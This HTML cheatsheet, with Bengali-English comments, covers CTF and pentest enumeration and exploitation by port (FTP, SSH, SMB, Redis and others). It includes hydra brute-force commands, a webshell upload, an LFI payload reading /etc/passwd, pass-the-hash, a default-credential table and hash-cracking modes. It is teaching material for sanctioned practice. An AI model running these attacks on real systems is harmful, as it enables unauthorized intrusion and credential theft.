<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>CTF Services Cheatsheet</title>
<style>
  :root{color-scheme:light dark;}
  body{max-width:900px;margin:0 auto;padding:32px 20px;
    font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Helvetica,Arial,sans-serif;
    line-height:1.6;color:#1f2328;background:#fff;}
  @media (prefers-color-scheme: dark){
    body{color:#e6edf3;background:#0d1117;}
    h1,h2,h3{border-color:#30363d!important;}
    code{background:#6e768166;}
    pre{background:#161b22!important;border:1px solid #30363d;}
    table th,table td{border-color:#30363d!important;}
    table tr:nth-child(2n){background:#161b22;}
    a{color:#4493f8;} blockquote{color:#9198a1;border-color:#30363d;} hr{background:#30363d;}
  }
  h1,h2,h3{font-weight:600;line-height:1.25;margin-top:24px;margin-bottom:16px;}
  h1{font-size:2em;border-bottom:1px solid #d0d7de;padding-bottom:.3em;}
  h2{font-size:1.5em;border-bottom:1px solid #d0d7de;padding-bottom:.3em;}
  h3{font-size:1.25em;}
  a{color:#0969da;text-decoration:none;} a:hover{text-decoration:underline;}
  code{font-family:ui-monospace,SFMono-Regular,Consolas,monospace;font-size:85%;
    background:#afb8c133;padding:.2em .4em;border-radius:6px;}
  pre{background:#f6f8fa;padding:16px;border-radius:6px;overflow:auto;}
  pre code{background:none;padding:0;font-size:85%;}
  table{border-collapse:collapse;width:100%;margin:16px 0;display:block;overflow:auto;}
  table th,table td{border:1px solid #d0d7de;padding:6px 13px;}
  table th{font-weight:600;} table tr:nth-child(2n){background:#f6f8fa;}
  blockquote{color:#59636e;border-left:.25em solid #d0d7de;padding:0 1em;margin:0;}
  hr{height:1px;background:#d0d7de;border:0;margin:24px 0;} ul,ol{padding-left:2em;}
</style></head><body>
<h1 id="ctf-services-enumeration-exploitation-cheatsheet">🛡️ CTF Services Enumeration &amp; Exploitation Cheatsheet</h1>
<blockquote>
<p>Common port/service gula open pele ki korbe, kivabe enumerate korbe, ar
auth/password badha ashle credential kemne acquire korbe — protita command-er
pashe explain kora. Practice/CTF (TryHackMe, HTB) ar authorized pentest-er jonno.</p>
</blockquote>
<p><strong>Legend:</strong> <code>TARGET</code> = victim IP · <code>WORDLIST</code> = <code>/usr/share/wordlists/rockyou.txt</code></p>
<hr />
<h2 id="table-of-contents">📑 Table of Contents</h2>
<ul>
<li><a href="#0-recon--shuru-ekhane">0. Recon</a></li>
<li><a href="#21--ftp">21 — FTP</a> · <a href="#22--ssh">22 — SSH</a> · <a href="#23--telnet">23 — Telnet</a> · <a href="#25--smtp">25 — SMTP</a> · <a href="#53--dns">53 — DNS</a></li>
<li><a href="#80--443--https">80/443 — HTTP(S)</a> · <a href="#110--143--pop3--imap">110/143 — POP3/IMAP</a> · <a href="#139--445--smb">139/445 — SMB</a></li>
<li><a href="#161--snmp">161 — SNMP</a> · <a href="#389--ldap">389 — LDAP</a> · <a href="#1433--mssql">1433 — MSSQL</a> · <a href="#2049--nfs">2049 — NFS</a></li>
<li><a href="#3306--mysql">3306 — MySQL</a> · <a href="#3389--rdp">3389 — RDP</a> · <a href="#5432--postgresql">5432 — PostgreSQL</a> · <a href="#5900--vnc">5900 — VNC</a> · <a href="#6379--redis">6379 — Redis</a></li>
<li><a href="#-credential-acquisition">🔑 Credentials</a> · <a href="#-hash-cracking">🧩 Hash Cracking</a> · <a href="#-default-credentials">📜 Defaults</a></li>
</ul>
<hr />
<h2 id="0-recon-shuru-ekhane">0. Recon — shuru ekhane</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># -p-        : shob 65535 port scan kore (kono port miss hobe na)</span>
<span class="c1"># --min-rate : per second minimum 5000 packet pathay (fast kore)</span>
<span class="c1"># -T4        : timing aggressive (druto, kintu noisy)</span>
<span class="c1"># -oN        : output normal format-e file-e save</span>
nmap<span class="w"> </span>-p-<span class="w"> </span>--min-rate<span class="w"> </span><span class="m">5000</span><span class="w"> </span>-T4<span class="w"> </span>TARGET<span class="w"> </span>-oN<span class="w"> </span>ports.txt

<span class="c1"># -sC : default NSE scripts chalay (banner, config, common info)</span>
<span class="c1"># -sV : protita service-er exact version detect kore</span>
<span class="c1"># -p  : shudhu ei port gula (upor-e paowa open port gula boshao)</span>
nmap<span class="w"> </span>-sC<span class="w"> </span>-sV<span class="w"> </span>-p<span class="w"> </span><span class="m">21</span>,22,80,445<span class="w"> </span>TARGET<span class="w"> </span>-oN<span class="w"> </span>services.txt

<span class="c1"># -sU : UDP scan (SNMP/DNS TCP-te dhora pore na, miss korona)</span>
<span class="c1"># --top-ports 20 : shobcheye common 20 ta UDP port</span>
sudo<span class="w"> </span>nmap<span class="w"> </span>-sU<span class="w"> </span>--top-ports<span class="w"> </span><span class="m">20</span><span class="w"> </span>TARGET

<span class="c1"># --script vuln : known vulnerability detect korar NSE scripts chalay</span>
nmap<span class="w"> </span>--script<span class="w"> </span>vuln<span class="w"> </span>-p<span class="w"> </span>&lt;ports&gt;<span class="w"> </span>TARGET
</code></pre></div>

<p><strong>Rule:</strong> protita service-er <strong>version note koro</strong> → <code>searchsploit &lt;service&gt; &lt;version&gt;</code> → known exploit ache kina dekho.</p>
<hr />
<h2 id="21-ftp">21 — FTP</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># --script ftp-* : shob FTP-related script (anon-login check soho)</span>
nmap<span class="w"> </span>-sV<span class="w"> </span>--script<span class="w"> </span>ftp-*<span class="w"> </span>-p21<span class="w"> </span>TARGET
</code></pre></div>

<div class="codehilite"><pre><span></span><code>ftp<span class="w"> </span>TARGET<span class="w">        </span><span class="c1"># FTP server-e connect; user: anonymous, pass: (blank/Enter)</span>
<span class="c1"># dhuke jawar por bhitore:</span>
ls<span class="w"> </span>-la<span class="w">            </span><span class="c1"># shob file+folder list (hidden soho)</span>
binary<span class="w">            </span><span class="c1"># binary mode on (image/zip/exe download-er age — nahole corrupt hoy)</span>
get<span class="w"> </span>flag.txt<span class="w">      </span><span class="c1"># ekta file download</span>
mget<span class="w"> </span>*<span class="w">            </span><span class="c1"># shob file ekbare download</span>
put<span class="w"> </span>shell.php<span class="w">     </span><span class="c1"># file UPLOAD (write access thakle — webshell rakhte)</span>
</code></pre></div>

<ul>
<li><strong>Known exploit:</strong> <code>vsftpd 2.3.4</code> → built-in backdoor → <code>searchsploit vsftpd</code> (instant root)</li>
</ul>
<div class="codehilite"><pre><span></span><code><span class="c1"># anonymous na hole password brute force:</span>
<span class="c1"># -L : username list   -P : password list   ftp:// : protocol module</span>
hydra<span class="w"> </span>-L<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>ftp://TARGET
</code></pre></div>

<hr />
<h2 id="22-ssh">22 — SSH</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># ssh-auth-methods : kon login method allowed (password/key) dekhay</span>
nmap<span class="w"> </span>-sV<span class="w"> </span>--script<span class="w"> </span>ssh-auth-methods<span class="w"> </span>-p22<span class="w"> </span>TARGET
</code></pre></div>

<div class="codehilite"><pre><span></span><code>ssh<span class="w"> </span>user@TARGET<span class="w">              </span><span class="c1"># normal password diye login</span>
chmod<span class="w"> </span><span class="m">600</span><span class="w"> </span>id_rsa<span class="w">             </span><span class="c1"># key file-er permission thik koro (nahole ssh reject kore)</span>
ssh<span class="w"> </span>-i<span class="w"> </span>id_rsa<span class="w"> </span>user@TARGET<span class="w">    </span><span class="c1"># private key diye login (-i = identity file)</span>
</code></pre></div>

<div class="codehilite"><pre><span></span><code><span class="c1"># password brute force (-t 4 = 4 parallel; SSH-e beshi dile block hote pare)</span>
hydra<span class="w"> </span>-l<span class="w"> </span>user<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>ssh://TARGET<span class="w"> </span>-t<span class="w"> </span><span class="m">4</span>

<span class="c1"># passphrase-protected private key crack:</span>
ssh2john<span class="w"> </span>id_rsa<span class="w"> </span>&gt;<span class="w"> </span>key.hash<span class="w">                </span><span class="c1"># key ke john-er crackable hash-e convert</span>
john<span class="w"> </span>--wordlist<span class="o">=</span>WORDLIST<span class="w"> </span>key.hash<span class="w">         </span><span class="c1"># rockyou diye passphrase crack</span>
john<span class="w"> </span>--show<span class="w"> </span>key.hash<span class="w">                       </span><span class="c1"># cracked passphrase dekhao</span>
</code></pre></div>

<blockquote>
<p>SSH brute force slow + fail2ban thakte pare। Credential/key onno jayga theke pele preferred।</p>
</blockquote>
<hr />
<h2 id="23-telnet">23 — Telnet</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>-sV<span class="w"> </span>--script<span class="w"> </span>telnet-*<span class="w"> </span>-p23<span class="w"> </span>TARGET<span class="w">        </span><span class="c1"># version + telnet scripts</span>
telnet<span class="w"> </span>TARGET<span class="w">                                  </span><span class="c1"># direct connect, weak/default creds try</span>
hydra<span class="w"> </span>-L<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>telnet://TARGET<span class="w"> </span><span class="c1"># brute force</span>
</code></pre></div>

<blockquote>
<p>Telnet plaintext — network sniff koreo (wireshark) credentials pawa jay।</p>
</blockquote>
<hr />
<h2 id="25-smtp">25 — SMTP</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># smtp-enum-users : valid username guess kore (VRFY/EXPN command diye)</span>
nmap<span class="w"> </span>--script<span class="w"> </span>smtp-enum-users,smtp-commands<span class="w"> </span>-p25<span class="w"> </span>TARGET

<span class="c1"># -M VRFY : VRFY method diye user verify   -U : try korar username list</span>
smtp-user-enum<span class="w"> </span>-M<span class="w"> </span>VRFY<span class="w"> </span>-U<span class="w"> </span>users.txt<span class="w"> </span>-t<span class="w"> </span>TARGET
</code></pre></div>

<blockquote>
<p>Paowa valid username gula SSH/FTP/web brute force-e kaje debe।</p>
</blockquote>
<hr />
<h2 id="53-dns">53 — DNS</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># axfr : zone transfer — misconfigured hole PURA domain-er record dump kore</span>
dig<span class="w"> </span>axfr<span class="w"> </span>@TARGET<span class="w"> </span>domain.thm

<span class="c1"># subdomain brute force (vhost/subdomain ber kora)</span>
gobuster<span class="w"> </span>dns<span class="w"> </span>-d<span class="w"> </span>domain.thm<span class="w"> </span>-w<span class="w"> </span>subdomains.txt
</code></pre></div>

<blockquote>
<p><code>/etc/hosts</code>-e <code>TARGET domain.thm</code> line add korte bhulo na, nahole naam resolve hobe na।</p>
</blockquote>
<hr />
<h2 id="80-443-https">80 / 443 — HTTP(S)</h2>
<div class="codehilite"><pre><span></span><code>whatweb<span class="w"> </span>http://TARGET<span class="w">        </span><span class="c1"># tech stack detect (CMS, framework, server version)</span>
nikto<span class="w"> </span>-h<span class="w"> </span>http://TARGET<span class="w">       </span><span class="c1"># common web vuln + misconfig scan</span>

<span class="c1"># directory/file brute force:</span>
<span class="c1"># -u : target URL   -w : wordlist   -x : ei extension gula-o try kore</span>
gobuster<span class="w"> </span>dir<span class="w"> </span>-u<span class="w"> </span>http://TARGET<span class="w"> </span>-w<span class="w"> </span>/usr/share/wordlists/dirb/common.txt<span class="w"> </span>-x<span class="w"> </span>php,txt,html

<span class="c1"># vhost brute (same IP-te alada site)</span>
gobuster<span class="w"> </span>vhost<span class="w"> </span>-u<span class="w"> </span>http://TARGET<span class="w"> </span>-w<span class="w"> </span>subdomains.txt
</code></pre></div>

<p><strong>Manual check:</strong> <code>robots.txt</code>, page source (Ctrl+U), <code>/admin</code>, default creds, CMS version → <code>searchsploit</code>।</p>
<div class="codehilite"><pre><span></span><code><span class="c1"># login form brute force (hydra http-post-form):</span>
<span class="c1">#  part1 /admin/        = form-er action (path)</span>
<span class="c1">#  part2 user=^USER^... = input field er name (^USER^/^PASS^ = placeholder)</span>
<span class="c1">#  part3 F=invalid      = login FAIL hole page-e asha text (ekta shobdo)</span>
hydra<span class="w"> </span>-l<span class="w"> </span>admin<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>TARGET<span class="w"> </span>http-post-form<span class="w"> </span><span class="se">\</span>
<span class="w">  </span><span class="s2">"/admin/:user=^USER^&amp;pass=^PASS^:F=invalid"</span>
</code></pre></div>

<div class="codehilite"><pre><span></span><code><span class="c1"># SQL injection auto-exploit</span>
sqlmap<span class="w"> </span>-u<span class="w"> </span><span class="s2">"http://TARGET/page.php?id=1"</span><span class="w"> </span>--dbs<span class="w">      </span><span class="c1"># database gula dump</span>
</code></pre></div>

<blockquote>
<p>Other web vulns: LFI (<code>?page=../../../../etc/passwd</code>), file upload → webshell, command injection।</p>
</blockquote>
<hr />
<h2 id="110-143-pop3-imap">110 / 143 — POP3 / IMAP</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>-sV<span class="w"> </span>--script<span class="w"> </span>pop3-*,imap-*<span class="w"> </span>-p110,143<span class="w"> </span>TARGET<span class="w">   </span><span class="c1"># version + enum scripts</span>
hydra<span class="w"> </span>-l<span class="w"> </span>user<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>pop3://TARGET<span class="w">            </span><span class="c1"># mailbox brute force</span>
</code></pre></div>

<blockquote>
<p>Mailbox-e credential/flag/reset-link thakte pare।</p>
</blockquote>
<hr />
<h2 id="139-445-smb">139 / 445 — SMB</h2>
<div class="codehilite"><pre><span></span><code>enum4linux<span class="w"> </span>-a<span class="w"> </span>TARGET<span class="w">                 </span><span class="c1"># -a = all: shares, users, groups, OS info (best single command)</span>
smbclient<span class="w"> </span>-L<span class="w"> </span>//TARGET/<span class="w"> </span>-N<span class="w">            </span><span class="c1"># -L = share list, -N = no password (anonymous)</span>
<span class="c1"># smb-enum-shares : share list | smb-vuln-* : EternalBlue type vuln check</span>
nmap<span class="w"> </span>--script<span class="w"> </span>smb-enum-shares,smb-enum-users,smb-vuln-*<span class="w"> </span>-p445<span class="w"> </span>TARGET
</code></pre></div>

<div class="codehilite"><pre><span></span><code>smbclient<span class="w"> </span>//TARGET/share<span class="w"> </span>-N<span class="w">          </span><span class="c1"># ekta share-e anonymous connect</span>
<span class="c1"># bhitore: ls / get &lt;file&gt; / put &lt;file&gt;  (FTP-r motoi)</span>
</code></pre></div>

<ul>
<li><strong>Known exploit:</strong> EternalBlue (MS17-010) → <code>nmap --script smb-vuln-ms17-010 -p445 TARGET</code></li>
</ul>
<div class="codehilite"><pre><span></span><code>hydra<span class="w"> </span>-L<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>smb://TARGET<span class="w">                  </span><span class="c1"># password brute</span>
crackmapexec<span class="w"> </span>smb<span class="w"> </span>TARGET<span class="w"> </span>-u<span class="w"> </span>users.txt<span class="w"> </span>-p<span class="w"> </span>WORDLIST<span class="w">             </span><span class="c1"># SMB credential spray</span>
crackmapexec<span class="w"> </span>smb<span class="w"> </span>TARGET<span class="w"> </span>-u<span class="w"> </span>user<span class="w"> </span>-H<span class="w"> </span>&lt;NTLM-hash&gt;<span class="w">               </span><span class="c1"># pass-the-hash (hash diyei login)</span>
</code></pre></div>

<hr />
<h2 id="161-snmp-udp">161 — SNMP (UDP)</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># -v2c : SNMP version 2c   -c public : 'public' = default community string (password-r moto)</span>
snmpwalk<span class="w"> </span>-v2c<span class="w"> </span>-c<span class="w"> </span>public<span class="w"> </span>TARGET
onesixtyone<span class="w"> </span>-c<span class="w"> </span>communities.txt<span class="w"> </span>TARGET<span class="w">   </span><span class="c1"># community string brute force</span>
snmp-check<span class="w"> </span>TARGET<span class="w">                        </span><span class="c1"># sundor formatted output (users, processes, software)</span>
</code></pre></div>

<blockquote>
<p>SNMP-e prai username, running process, config, even plaintext password leak hoy।</p>
</blockquote>
<hr />
<h2 id="389-ldap">389 — LDAP</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>--script<span class="w"> </span>ldap-search<span class="w"> </span>-p389<span class="w"> </span>TARGET<span class="w">                         </span><span class="c1"># LDAP info dump</span>
<span class="c1"># -x : anonymous bind   -b : search base (domain structure)</span>
ldapsearch<span class="w"> </span>-x<span class="w"> </span>-H<span class="w"> </span>ldap://TARGET<span class="w"> </span>-b<span class="w"> </span><span class="s2">"dc=domain,dc=thm"</span>
</code></pre></div>

<blockquote>
<p>User/group/domain info dump — Active Directory environment-e khub kaje lage।</p>
</blockquote>
<hr />
<h2 id="1433-mssql">1433 — MSSQL</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># ms-sql-empty-password : blank password-wala account check kore</span>
nmap<span class="w"> </span>--script<span class="w"> </span>ms-sql-info,ms-sql-empty-password<span class="w"> </span>-p1433<span class="w"> </span>TARGET
hydra<span class="w"> </span>-L<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>mssql://TARGET<span class="w">                  </span><span class="c1"># brute force</span>
impacket-mssqlclient<span class="w"> </span>user:pass@TARGET<span class="w">                          </span><span class="c1"># DB shell-e login</span>
<span class="c1"># login-er por xp_cmdshell enable kore OS command run kora jay (RCE)</span>
</code></pre></div>

<hr />
<h2 id="2049-nfs">2049 — NFS</h2>
<div class="codehilite"><pre><span></span><code>showmount<span class="w"> </span>-e<span class="w"> </span>TARGET<span class="w">                              </span><span class="c1"># exported share gula dekhao</span>
mkdir<span class="w"> </span>/mnt/nfs
sudo<span class="w"> </span>mount<span class="w"> </span>-t<span class="w"> </span>nfs<span class="w"> </span>TARGET:/share<span class="w"> </span>/mnt/nfs<span class="w">         </span><span class="c1"># share-ta local-e mount koro</span>
</code></pre></div>

<blockquote>
<p><strong>root_squash off</strong> thakle file ownership abuse kore privilege escalation kora jay।</p>
</blockquote>
<hr />
<h2 id="3306-mysql">3306 — MySQL</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>--script<span class="w"> </span>mysql-*<span class="w"> </span>-p3306<span class="w"> </span>TARGET<span class="w">              </span><span class="c1"># version + empty-password + enum</span>
mysql<span class="w"> </span>-h<span class="w"> </span>TARGET<span class="w"> </span>-u<span class="w"> </span>root<span class="w"> </span>-p<span class="w">                       </span><span class="c1"># -h host, -u user; default root/(blank) try</span>
hydra<span class="w"> </span>-l<span class="w"> </span>root<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>mysql://TARGET<span class="w">         </span><span class="c1"># brute force</span>
<span class="c1"># login-er por:  show databases;  use &lt;db&gt;;  select * from users;</span>
</code></pre></div>

<blockquote>
<p><code>users</code> table-e hash pele → john/hashcat diye crack।</p>
</blockquote>
<hr />
<h2 id="3389-rdp">3389 — RDP</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>--script<span class="w"> </span>rdp-*<span class="w"> </span>-p3389<span class="w"> </span>TARGET<span class="w">                </span><span class="c1"># RDP info + NLA check</span>
hydra<span class="w"> </span>-l<span class="w"> </span>administrator<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>rdp://TARGET<span class="w">  </span><span class="c1"># brute force</span>
xfreerdp<span class="w"> </span>/u:user<span class="w"> </span>/p:pass<span class="w"> </span>/v:TARGET<span class="w">               </span><span class="c1"># /u user /p pass /v target → connect</span>
</code></pre></div>

<hr />
<h2 id="5432-postgresql">5432 — PostgreSQL</h2>
<div class="codehilite"><pre><span></span><code>hydra<span class="w"> </span>-l<span class="w"> </span>postgres<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>postgres://TARGET<span class="w">  </span><span class="c1"># brute force</span>
psql<span class="w"> </span>-h<span class="w"> </span>TARGET<span class="w"> </span>-U<span class="w"> </span>postgres<span class="w">                       </span><span class="c1"># default postgres/postgres try</span>
</code></pre></div>

<hr />
<h2 id="5900-vnc">5900 — VNC</h2>
<div class="codehilite"><pre><span></span><code>nmap<span class="w"> </span>--script<span class="w"> </span>vnc-*<span class="w"> </span>-p5900<span class="w"> </span>TARGET<span class="w">                </span><span class="c1"># VNC info + auth check</span>
hydra<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>vnc://TARGET<span class="w">                   </span><span class="c1"># VNC-te usually username lage na, shudhu -P</span>
vncviewer<span class="w"> </span>TARGET:5900<span class="w">                            </span><span class="c1"># GUI session-e connect</span>
</code></pre></div>

<hr />
<h2 id="6379-redis">6379 — Redis</h2>
<div class="codehilite"><pre><span></span><code>redis-cli<span class="w"> </span>-h<span class="w"> </span>TARGET<span class="w">        </span><span class="c1"># -h host; onek Redis NO-AUTH (direct dhuke jay)</span>
<span class="c1"># bhitore:</span>
<span class="c1">#   INFO            -&gt; server info</span>
<span class="c1">#   CONFIG GET dir  -&gt; data directory (SSH key/webshell drop-er jonno)</span>
<span class="c1">#   KEYS *          -&gt; shob key (flag/data thakte pare)</span>
</code></pre></div>

<blockquote>
<p>Unauth Redis → SSH key write ba webshell drop kore RCE kora jay।</p>
</blockquote>
<hr />
<h2 id="credential-acquisition">🔑 Credential Acquisition</h2>
<div class="codehilite"><pre><span></span><code><span class="c1"># hydra — general: shudhu protocol module badlao</span>
<span class="c1"># -L userlist  -P passlist   (-l / -p single value-er jonno)</span>
hydra<span class="w"> </span>-L<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>&lt;proto&gt;://TARGET
<span class="c1"># proto: ssh, ftp, smb, mysql, rdp, postgres, vnc, pop3, http-post-form...</span>

hydra<span class="w"> </span>-l<span class="w"> </span>admin<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>TARGET<span class="w"> </span>http-post-form<span class="w"> </span><span class="s2">"/login:u=^USER^&amp;p=^PASS^:F=fail"</span>

medusa<span class="w"> </span>-h<span class="w"> </span>TARGET<span class="w"> </span>-U<span class="w"> </span>users.txt<span class="w"> </span>-P<span class="w"> </span>WORDLIST<span class="w"> </span>-M<span class="w"> </span>ssh<span class="w">    </span><span class="c1"># hydra-r alternative (-M = module)</span>

crackmapexec<span class="w"> </span>smb<span class="w"> </span>TARGET<span class="w"> </span>-u<span class="w"> </span>users.txt<span class="w"> </span>-p<span class="w"> </span>WORDLIST<span class="w">    </span><span class="c1"># Windows/SMB credential spray</span>
</code></pre></div>

<div class="codehilite"><pre><span></span><code>cewl<span class="w"> </span>http://TARGET<span class="w"> </span>-w<span class="w"> </span>custom_words.txt<span class="w">   </span><span class="c1"># website-er text theke custom wordlist banay</span>
</code></pre></div>

<p><strong>Credential kothay khuji (CTF):</strong>
- FTP/SMB/NFS anonymous share → config/backup file
- Web page source, <code>robots.txt</code>, HTML comment, <code>/backup</code>, <code>.git</code> folder
- Database <code>users</code> table
- <code>snmpwalk</code> output
- Download kora file: <code>cat</code>, <code>strings &lt;file&gt;</code>, <code>grep -ri pass .</code>
- Stego image: <code>steghide extract -sf img.jpg</code>, <code>binwalk</code>, <code>exiftool</code>
- <strong>Reused password</strong> — ek service-er pass onno service-e try koro (CTF-e khub common!)</p>
<hr />
<h2 id="hash-cracking">🧩 Hash Cracking</h2>
<div class="codehilite"><pre><span></span><code>haiti<span class="w"> </span>&lt;hash&gt;<span class="w">            </span><span class="c1"># hash type identify + hashcat/john mode suggest (best)</span>
hashid<span class="w"> </span>&lt;hash&gt;<span class="w">           </span><span class="c1"># alternative identifier</span>

<span class="c1"># hashcat:  -m mode  -a 0 straight(dictionary)  -r rules (word mangling)</span>
hashcat<span class="w"> </span>-m<span class="w"> </span>&lt;mode&gt;<span class="w"> </span>-a<span class="w"> </span><span class="m">0</span><span class="w"> </span>hash.txt<span class="w"> </span>WORDLIST<span class="w"> </span>-r<span class="w"> </span>/usr/share/hashcat/rules/best64.rule
hashcat<span class="w"> </span>-m<span class="w"> </span>&lt;mode&gt;<span class="w"> </span>hash.txt<span class="w"> </span>--show<span class="w">         </span><span class="c1"># cracked result dekhao</span>

<span class="c1"># john:</span>
john<span class="w"> </span>--wordlist<span class="o">=</span>WORDLIST<span class="w"> </span>hash.txt<span class="w">         </span><span class="c1"># crack</span>
john<span class="w"> </span>--show<span class="w"> </span>hash.txt<span class="w">                        </span><span class="c1"># result dekhao</span>
</code></pre></div>

<p><strong>Common <code>-m</code> modes:</strong> MD5=<code>0</code> · SHA1=<code>100</code> · SHA256=<code>1400</code> · sha512crypt<code>$6$</code>=<code>1800</code> · md5crypt<code>$1$</code>=<code>500</code> · bcrypt<code>$2*$</code>=<code>3200</code> · NTLM=<code>1000</code> · WPA=<code>22000</code> · SSH key=<code>22921</code></p>
<p><strong>Salted (salt alada, <code>hash:salt</code> format):</strong> sha1(pass.salt)=<code>110</code> · sha1(salt.pass)=<code>120</code> · md5(pass.salt)=<code>10</code> · md5(salt.pass)=<code>20</code></p>
<div class="codehilite"><pre><span></span><code><span class="c1"># file/key -&gt; john hash converter (tarpor john/hashcat)</span>
ssh2john<span class="w"> </span>id_rsa<span class="w"> </span>&gt;<span class="w"> </span>h<span class="w">       </span><span class="c1"># SSH private key passphrase</span>
zip2john<span class="w"> </span>file.zip<span class="w"> </span>&gt;<span class="w"> </span>h<span class="w">     </span><span class="c1"># zip file password</span>
rar2john<span class="w"> </span>file.rar<span class="w"> </span>&gt;<span class="w"> </span>h<span class="w">     </span><span class="c1"># rar file password</span>
office2john<span class="w"> </span>file.docx<span class="w"> </span>&gt;<span class="w"> </span>h<span class="w"> </span><span class="c1"># Word/Excel/PPT password</span>
</code></pre></div>

<hr />
<h2 id="default-credentials">📜 Default Credentials</h2>
<table>
<thead>
<tr>
<th>Service</th>
<th>Default</th>
</tr>
</thead>
<tbody>
<tr>
<td>MySQL</td>
<td><code>root</code> / (blank)</td>
</tr>
<tr>
<td>PostgreSQL</td>
<td><code>postgres</code> / <code>postgres</code></td>
</tr>
<tr>
<td>Tomcat</td>
<td><code>tomcat</code>/<code>tomcat</code>, <code>admin</code>/<code>admin</code></td>
</tr>
<tr>
<td>Jenkins</td>
<td><code>admin</code> / <code>admin</code></td>
</tr>
<tr>
<td>phpMyAdmin</td>
<td><code>root</code> / (blank)</td>
</tr>
<tr>
<td>Redis</td>
<td>(no auth)</td>
</tr>
<tr>
<td>SNMP</td>
<td>community <code>public</code> / <code>private</code></td>
</tr>
<tr>
<td>Router/IoT</td>
<td><code>admin</code>/<code>admin</code>, <code>admin</code>/<code>password</code></td>
</tr>
</tbody>
</table>
<blockquote>
<p>First try always: <strong>anonymous / default / blank</strong> → tarpor brute force। Ekta service-e paowa password <strong>onno service-e reuse</strong> kore dekho।</p>
</blockquote>
<hr />
<h3 id="general-ctf-methodology">🧭 General CTF Methodology</h3>
<ol>
<li><strong>Scan</strong> — full port + version (<code>nmap -p- -sCV</code>)</li>
<li><strong>Enumerate</strong> — protita service, version note, anonymous/default try</li>
<li><strong>Search</strong> — <code>searchsploit &lt;version&gt;</code>, known CVE</li>
<li><strong>Acquire creds</strong> — anonymous → default → brute force → hash crack → reuse</li>
<li><strong>Access</strong> — login / exploit → foothold</li>
<li><strong>Loot &amp; pivot</strong> — file, creds, flag → next service</li>
<li><strong>Privesc</strong> — <code>linpeas.sh</code> / <code>winPEAS.exe</code> → root/SYSTEM</li>
</ol>
<hr />
<p><em>Made for learning. Only use on systems you own or are authorized to test.</em></p>
</body></html>